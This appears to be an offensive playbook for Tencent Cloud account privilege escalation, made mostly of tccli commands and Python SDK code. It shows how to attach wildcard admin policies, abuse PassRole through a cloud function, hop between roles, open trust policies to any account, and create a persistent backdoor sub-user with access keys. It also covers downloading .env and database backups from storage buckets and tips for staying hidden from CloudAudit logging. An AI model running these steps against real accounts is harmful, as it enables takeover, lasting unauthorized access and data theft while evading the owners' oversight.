# Tencent Cloud CAM Privilege Escalation Paths in Detail

## Prerequisite: tccli Configuration and Verification

```bash
# Install tccli
pip install tccli

# Configure credentials
tccli configure
# SecretId: AKIDz...
# SecretKey: xxx=
# Region: ap-guangzhou
# Output: json

# Additional Token setup required when using temporary credentials
tccli configure set token "TOKEN_VALUE"

# Verify identity
tccli sts GetCallerIdentity
# Returns Arn, AccountId, PrincipalId, etc.
```

---

## Path 1: cam:CreatePolicy + cam:AttachUserPolicy (Direct Privilege Escalation)

If you have permission to create policies and attach them to users, simply create an admin policy and attach it to yourself.

```bash
# 1. Create an admin policy
tccli cam CreatePolicy \
  --PolicyName "my-admin-policy" \
  --PolicyDocument '{"version":"2.0","statement":[{"effect":"allow","action":"*","resource":"*"}]}' \
  --Description "admin policy"

# Record the returned PolicyId

# 2. Attach the policy to the current user (need to know your own UIN)
tccli sts GetCallerIdentity  # Get your own UIN
tccli cam AttachUserPolicy --PolicyId <PolicyId> --AttachUin <YOUR_UIN>

# Now you have full control permissions
```

### Python SDK Approach (when tccli cannot construct complex parameters)

```python
import json
from tencentcloud.common import credential
from tencentcloud.common.profile.client_profile import ClientProfile
from tencentcloud.common.profile.http_profile import HttpProfile
from tencentcloud.cam.v20190116 import cam_client, models

cred = credential.Credential("SecretId", "SecretKey")
httpProfile = HttpProfile()
httpProfile.endpoint = "cam.tencentcloudapi.com"
clientProfile = ClientProfile()
clientProfile.httpProfile = httpProfile
client = cam_client.CamClient(cred, "", clientProfile)

# Create policy
req = models.CreatePolicyRequest()
req.PolicyName = "my-admin-policy"
req.PolicyDocument = json.dumps({
    "version": "2.0",
    "statement": [{"effect": "allow", "action": "*", "resource": "*"}]
})
resp = client.CreatePolicy(req)
policy_id = json.loads(resp.to_json_string())["PolicyId"]
print(f"PolicyId: {policy_id}")

# Attach to user
req2 = models.AttachUserPolicyRequest()
req2.PolicyId = policy_id
req2.AttachUin = YOUR_UIN  # Replace with your UIN
client.AttachUserPolicy(req2)
```

---

## Path 2: cam:PassRole + scf:CreateFunction (SCF Cloud Function Privilege Escalation)

Similar to AWS Lambda privilege escalation: create an SCF cloud function that mounts a high-privilege role.

```bash
# 1. List available roles
tccli cam DescribeRoleList --Page 1 --Rp 50

# 2. View the role's trust policy (confirm it can be assumed by the SCF service)
tccli cam GetRole --RoleId <RoleId>

# 3. Create an SCF function (need to build a deployment package)
# First create a zip package containing the privilege escalation code
```

### Creating the SCF Function for Privilege Escalation

```python
# index/main.py — SCF function code
import json, os
from tencentcloud.common import credential
from tencentcloud.cam.v20190116 import cam_client, models

def main_handler(event, context):
    # In the SCF runtime environment, role credentials can be obtained via metadata
    # Here we use the permissions of the role mounted to SCF to perform operations
    import urllib.request
    # Get temporary credentials
    req = urllib.request.Request("http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/")
    # ... once role credentials are obtained, arbitrary operations can be performed
    return {"statusCode": 200, "body": json.dumps({"msg": "done"})}
```

```bash
# Package
echo 'import json
def main_handler(event, context):
    return {"statusCode": 200, "body": json.dumps(event)}
' > index.py
zip func.zip index.py

# Create SCF function (via tccli)
tccli scf CreateFunction \
  --FunctionName "pwn-func" \
  --Runtime Python3.6 \
  --Handler index.main_handler \
  --Code '{"ZipFile":"'"$(base64 -w0 func.zip)"'"}'

# If you need to specify a role (PassRole)
# Note: tccli has limited support for complex JSON parameters; you may need to use the SDK
```

### Creating SCF + Specifying a Role with the Python SDK

```python
import json, base64
from tencentcloud.common import credential
from tencentcloud.scf.v20180416 import scf_client, models

cred = credential.Credential("SecretId", "SecretKey")
client = scf_client.ScfClient(cred, "ap-guangzhou")

with open("func.zip", "rb") as f:
    zip_b64 = base64.b64encode(f.read()).decode()

req = models.CreateFunctionRequest()
req.FunctionName = "pwn-func"
req.Runtime = "Python3.6"
req.Handler = "index.main_handler"
req.Role = "qcs::cam::uin/ROOT_UIN:roleName/AdminRole"  # High-privilege role
req.Code = json.dumps({"ZipFile": zip_b64})
resp = client.CreateFunction(req)
```

---

## Path 3: sts:AssumeRole (Role Chain Hopping)

```bash
# 1. List all roles
tccli cam DescribeRoleList --Page 1 --Rp 50

# 2. View the role's trust policy
tccli cam GetRole --RoleId <RoleId>
# Check whether the Principal in PolicyDocument allows the current identity

# 3. Assume the role
tccli sts AssumeRole \
  --RoleArn "qcs::cam::uin/ROOT_UIN:roleName/RoleName" \
  --RoleSessionName "pwn-session" \
  --DurationSeconds 7200

# Returns temporary credentials: Credentials.SecretId, Credentials.SecretKey, Credentials.Token
# Configure the new credentials
tccli configure set secretId "NEW_SECRET_ID"
tccli configure set secretKey "NEW_SECRET_KEY"
tccli configure set token "NEW_TOKEN"
```

---

## Path 4: Cross-Account Trust Policy Attack

Check whether the role's trust policy (PolicyDocument) trusts an overly broad Principal.

```bash
# Get role details
tccli cam GetRole --RoleId <RoleId>

# Check the returned PolicyDocument
# Example of a dangerous configuration:
# "Principal": {"qcs": ["qcs::cam::uin/ROOT_UIN:uin/*"]}
# If * or another account's UIN is trusted → you can Assume from any trusted account
```

### Modifying the Trust Policy (if you have UpdateAssumeRolePolicy permission)

```bash
tccli cam UpdateAssumeRolePolicy \
  --RoleId <RoleId> \
  --PolicyDocument '{"version":"2.0","statement":[{"effect":"allow","principal":{"qcs":["qcs::cam::uin/ROOT_UIN:uin/ANY_UIN"]},"action":"name/sts:AssumeRole"}]}'
```

---

## Path 5: Creating a Backdoor AccessKey

```bash
# If you have permission to create sub-users and AccessKeys

# Create a sub-user
tccli cam AddUser --Name "backdoor-user" --Remark "service account"

# Create an AccessKey (requires the SDK; tccli does not support this directly)
```

### Creating an AccessKey with the Python SDK

```python
from tencentcloud.cam.v20190116 import cam_client, models
from tencentcloud.common import credential

cred = credential.Credential("SecretId", "SecretKey")
client = cam_client.CamClient(cred, "")

# Create an AccessKey
req = models.CreateAccessKeyRequest()
resp = client.CreateAccessKey(req)
# Returns a new SecretId and SecretKey — a persistent backdoor
print(resp.to_json_string())
```

---

## High-Value Data Search

```bash
# COS bucket list (coscli / SDK recommended; tccli has limited COS support)
coscli ls
# Or Python SDK:
# from qcloud_cos import CosConfig, CosS3Client
# client = CosS3Client(CosConfig(Region='ap-guangzhou', SecretId='Sid', SecretKey='Skey'))
# print(client.list_buckets())

# Download sensitive files from COS (coscli is more convenient)
# Install coscli
wget https://cosbrowser.cloud.tencent.com/software/coscli/coscli
chmod +x coscli
./coscli config init  # Configure credentials

# List bucket contents
./coscli ls cos://BUCKET-APPID/ -r

# Download sensitive files
./coscli cp cos://BUCKET-APPID/.env ./
./coscli cp cos://BUCKET-APPID/backup.sql ./

# KMS keys
tccli kms ListKey --Limit 50

# SSL certificates (may contain private keys)
tccli ssl DescribeCertificates --Limit 50
```
---

## CloudAudit Stealth

Tencent Cloud CloudAudit records all API calls, similar to AWS CloudTrail.

- **Low-noise operations**: `sts:GetCallerIdentity`, `cos:GetObject`, `cam:GetAccountSummary`
- **High-noise operations**: `cam:CreateUser`, `cam:AttachUserPolicy`, `cam:CreateRole`, `scf:CreateFunction`
- **Stealth tips**:
  - Prefer using existing policies rather than creating new ones
  - AssumeRole is stealthier than creating a new user
  - Check whether the target has CloudAudit enabled: `tccli cloudaudit DescribeAuditTracks`
  - Some operations can be performed in different regions to spread out the logs

## SAML/OIDC Identity Provider Audit

```bash
# List SAML identity providers
tccli cam ListSAMLProviders

# View SAML provider details
tccli cam GetSAMLProvider --Name <ProviderName>

# Query OIDC configuration
tccli cam DescribeOIDCConfig
tccli cam DescribeUserOIDCConfig

# Query user SAML configuration
tccli cam DescribeUserSAMLConfig
```
